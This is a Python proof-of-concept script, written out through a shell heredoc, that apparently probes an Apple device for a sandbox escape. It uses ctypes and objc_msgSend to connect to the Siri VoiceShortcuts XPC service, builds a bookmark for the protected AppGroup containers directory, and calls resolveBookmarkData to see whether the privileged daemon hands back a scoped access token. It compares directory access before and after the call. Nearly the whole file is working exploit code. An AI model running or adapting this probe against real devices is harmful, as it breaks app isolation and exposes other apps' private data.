cat > ~/Documents/xuxich.py << 'PYEND'
#!/usr/bin/env python3
import ctypes, os, sys, time

LOG = "/tmp/hotd0g_probe.log"
try: os.remove(LOG)
except: pass

def w(s):
    try: open(LOG, "a").write(s + "\n")
    except: pass
    print(s, flush=True)

def check_dir(p):
    try:
        n = len(os.listdir(p))
        return "listable(%d)" % n
    except PermissionError:
        return "EPERM"
    except Exception as e:
        return "ERR:%s" % e

w("=== start ===")
target = "/private/var/mobile/Containers/Shared/AppGroup"
w("target: %s" % target)
w("before: %s" % check_dir(target))

w("=== dlopen FileProvider ===")
try:
    ctypes.CDLL("/System/Library/Frameworks/FileProvider.framework/FileProvider", mode=ctypes.RTLD_GLOBAL)
    w("FileProvider: loaded")
except Exception as e:
    w("FileProvider: FAIL %s" % e)

w("=== objc ===")
objc = ctypes.CDLL("/usr/lib/libobjc.A.dylib")
objc.objc_getClass.restype = ctypes.c_void_p
objc.objc_getClass.argtypes = [ctypes.c_char_p]
objc.sel_registerName.restype = ctypes.c_void_p
objc.sel_registerName.argtypes = [ctypes.c_char_p]
objc.objc_getProtocol.restype = ctypes.c_void_p
objc.objc_getProtocol.argtypes = [ctypes.c_char_p]

S = lambda n: objc.sel_registerName(n.encode())
C = lambda n: objc.objc_getClass(n.encode())

f_v    = ctypes.CFUNCTYPE(None, ctypes.c_void_p, ctypes.c_void_p)(("objc_msgSend", objc))
f_p    = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)(("objc_msgSend", objc))
f_p2   = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)(("objc_msgSend", objc))
f_b2   = ctypes.CFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)(("objc_msgSend", objc))
f_ul   = ctypes.CFUNCTYPE(ctypes.c_ulong, ctypes.c_void_p, ctypes.c_void_p)(("objc_msgSend", objc))
f_cstr = ctypes.CFUNCTYPE(ctypes.c_char_p, ctypes.c_void_p, ctypes.c_void_p)(("objc_msgSend", objc))
f_dbl  = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_double)(("objc_msgSend", objc))
f_init = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint64)(("objc_msgSend", objc))
f_bm   = ctypes.CFUNCTYPE(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)(("objc_msgSend", objc))
f_resolve = ctypes.CFUNCTYPE(None, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)(("objc_msgSend", objc))

w("=== protocol + interface ===")
p = objc.objc_getProtocol(b'VCVoiceShortcutManagerXPCInterface')
w("protocol: %s" % (hex(p) if p else None))
if not p:
    w("STOP"); sys.exit(0)

nsxpc = C("NSXPCConnection")
nss = C("NSString")
iface = f_p2(C("NSXPCInterface"), S("interfaceWithProtocol:"), p)
w("iface: %s" % (hex(iface) if iface else None))

w("=== connection ===")
buf = ctypes.create_string_buffer(b"com.apple.siri.VoiceShortcuts.xpc")
svc = f_p2(nss, S("stringWithUTF8String:"), ctypes.cast(buf, ctypes.c_void_p))
inst = f_p(nsxpc, S("alloc"))
conn = f_init(inst, S("initWithMachServiceName:options:"), svc, 0)
w("conn: %s" % (hex(conn) if conn else None))
f_p2(conn, S("setRemoteObjectInterface:"), iface)
f_v(conn, S("resume"))
time.sleep(1.5)
proxy = f_p(conn, S("remoteObjectProxy"))
w("proxy: %s" % (hex(proxy) if proxy else None))
if not proxy:
    w("STOP: no proxy"); sys.exit(0)

w("=== bookmark ===")
tb = ctypes.create_string_buffer(target.encode())
path_ns = f_p2(nss, S("stringWithUTF8String:"), ctypes.cast(tb, ctypes.c_void_p))
url = f_p2(C("NSURL"), S("fileURLWithPath:"), path_ns)
bm = f_bm(url, S("bookmarkDataWithOptions:includingResourceValuesForKeys:relativeToURL:error:"), 0, 0, 0, 0)
w("url: %s" % (hex(url) if url else None))
w("bm: %s" % (hex(bm) if bm else None))
if not bm:
    w("STOP: no bookmark"); sys.exit(0)
w("bm bytes: %d" % f_ul(bm, S("length")))

w("=== block ===")
class BlockDescriptor(ctypes.Structure):
    _fields_ = [("reserved", ctypes.c_ulong), ("size", ctypes.c_ulong)]

class BlockLiteral(ctypes.Structure):
    _fields_ = [
        ("isa", ctypes.c_void_p),
        ("flags", ctypes.c_int),
        ("reserved", ctypes.c_int),
        ("invoke", ctypes.c_void_p),
        ("descriptor", ctypes.POINTER(BlockDescriptor)),
    ]

INVOKE = ctypes.CFUNCTYPE(None, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)
result = {"done": False, "wrapper": None, "error": None, "scope_len": 0, "url": None, "err_domain": None}

def on_reply(block, wrapper, bookmark, error):
    result["done"] = True
    result["wrapper"] = wrapper
    result["error"] = error
    w(">>> CALLBACK")
    w("  wrapper: %s" % (hex(wrapper) if wrapper else None))
    w("  bookmark: %s" % (hex(bookmark) if bookmark else None))
    w("  error: %s" % (hex(error) if error else None))
    if error:
        try:
            dom = f_cstr(f_p(error, S("domain")), S("UTF8String"))
            if dom:
                result["err_domain"] = dom.decode("utf-8", "replace")
                w("  err.domain: %s" % result["err_domain"])
        except Exception as ex:
            w("  err.domain ex: %s" % ex)
    if wrapper:
        try:
            if f_b2(wrapper, S("respondsToSelector:"), S("scope")):
                scope = f_p(wrapper, S("scope"))
                if scope:
                    n = f_ul(scope, S("length"))
                    result["scope_len"] = n
                    w("  scope len: %d" % n)
        except Exception as ex:
            w("  scope ex: %s" % ex)
        try:
            if f_b2(wrapper, S("respondsToSelector:"), S("url")):
                wurl = f_p(wrapper, S("url"))
                if wurl:
                    upath = f_p(wurl, S("path"))
                    if upath:
                        cstr = f_cstr(upath, S("UTF8String"))
                        if cstr:
                            result["url"] = cstr.decode("utf-8", "replace")
                            w("  url: %s" % result["url"])
        except Exception as ex:
            w("  url ex: %s" % ex)

cb = INVOKE(on_reply)

libsystem = ctypes.CDLL("/usr/lib/libSystem.B.dylib")
try:
    isa_global = ctypes.c_void_p.in_dll(libsystem, "_NSConcreteGlobalBlock")
    isa_ptr = ctypes.addressof(isa_global)
    w("_NSConcreteGlobalBlock: %s" % hex(isa_ptr))
except Exception as e:
    w("_NSConcreteGlobalBlock FAIL: %s" % e)
    sys.exit(0)

descriptor = BlockDescriptor(reserved=0, size=32)
block = BlockLiteral()
block.isa = isa_ptr
block.flags = 0x10000000  # BLOCK_IS_GLOBAL
block.reserved = 0
block.invoke = ctypes.cast(cb, ctypes.c_void_p).value
block.descriptor = ctypes.pointer(descriptor)

w("block.isa: %s" % hex(block.isa))
w("block.invoke: %s" % hex(block.invoke))
w("block.descriptor.size: %d" % block.descriptor.contents.size)

w("=== calling resolveBookmarkData ===")
f_resolve(proxy, S("resolveBookmarkData:completion:"), bm, ctypes.addressof(block))
w("call sent, pumping runloop 8s...")

try:
    now = f_dbl(C("NSDate"), S("dateWithTimeIntervalSinceNow:"), 8.0)
    rl = f_p(C("NSRunLoop"), S("currentRunLoop"))
    f_p2(rl, S("runUntilDate:"), now)
except Exception as e:
    w("runloop ex: %s" % e)
    time.sleep(8)

w("=== summary ===")
w("callback received: %s" % result["done"])
w("wrapper: %s" % (hex(result["wrapper"]) if result["wrapper"] else None))
w("scope_len: %d" % result["scope_len"])
w("url: %s" % result["url"])
w("err_domain: %s" % result["err_domain"])
w("after: %s" % check_dir(target))

f_v(conn, S("invalidate"))
w("=== end ===")
PYEND
